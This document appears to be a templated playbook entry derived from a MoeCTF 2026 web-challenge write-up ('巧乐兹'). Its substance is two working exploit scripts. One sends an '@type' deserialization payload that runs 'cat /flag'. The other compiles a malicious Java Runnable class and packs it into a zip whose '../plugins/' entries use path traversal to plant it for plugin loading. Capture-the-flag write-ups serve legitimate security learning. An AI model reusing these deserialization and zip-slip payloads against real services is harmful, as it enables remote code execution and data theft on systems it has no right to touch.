# 巧乐兹

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-41E862D94939107F`
> Repository: XDSEC/MoeCTF_2026
> Original path: writeups/Lo4pca/Web.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/Lo4pca/Web.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

Public moectf 2026 write-up for 巧乐兹.

## Concept

Reproduce the documented solution for 巧乐兹 and recover the flag.

## Objective

Reproduce the documented solution for 巧乐兹 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
import requests
URL="http://127.0.0.1:50318"
data = {
  "@type": "com.example.demo.dto.MetricDTO",
  "valueByCommand": "cat /flag"
}
requests.put(f"{URL}/api/v1/notes", json=data)
print(requests.get(f"{URL}/api/v1/log").text)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
#谢谢你ds
import os
import zipfile
class_name="Evil" #URLClassLoader似乎会缓存已加载的的类，所以执行别的命令的话需要换类名
#ProcessBuilder执行时默认继承JVM的工作目录，因此是`./files`而不是`../files`
#java.nio.file.Paths.get同理
evil_java = rf'''
public class {class_name} implements Runnable {{
    public void run() {{
        try {{
            ProcessBuilder pb = new ProcessBuilder("/bin/sh", "-c", "cat /flag > ./files/out.txt");
            pb.redirectErrorStream(true);
            Process p = pb.start();
            p.waitFor();
        }} catch (Exception e) {{
            try {{
                java.nio.file.Files.writeString(
                    java.nio.file.Paths.get("./files/out.txt"),
                    "ERROR: " + e.toString()
                );
            }} catch (Exception ignored) {{}}
        }}
    }}
}}
'''
with open(f"{class_name}.java", "w") as f:
    f.write(evil_java)
os.system(f"javac {class_name}.java")   # produces *.class
service_dir = "META-INF/services"
os.makedirs(service_dir, exist_ok=True)
with open(os.path.join(service_dir, "java.lang.Runnable"), "w") as f:
    f.write(f"{class_name}\n")          # class name, one per line

zip_name = "evil.zip"
with zipfile.ZipFile(zip_name, "w", zipfile.ZIP_DEFLATED) as z:
    # Class file: goes to ./plugins/Evil.class
    z.writestr(f"../plugins/{class_name}.class", open(f"{class_name}.class", "rb").read())

    # Service descriptor: goes to ./plugins/META-INF/services/java.lang.Runnable
    z.writestr(
        "../plugins/META-INF/services/java.lang.Runnable",
        open(os.path.join(service_dir, "java.lang.Runnable"), "rb").read()
    )
os.remove(f"{class_name}.java")
os.remove(f"{class_name}.class")
print(f"[+] Created {zip_name}")
```

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `writeups/Lo4pca/Web.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/Lo4pca/Web.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
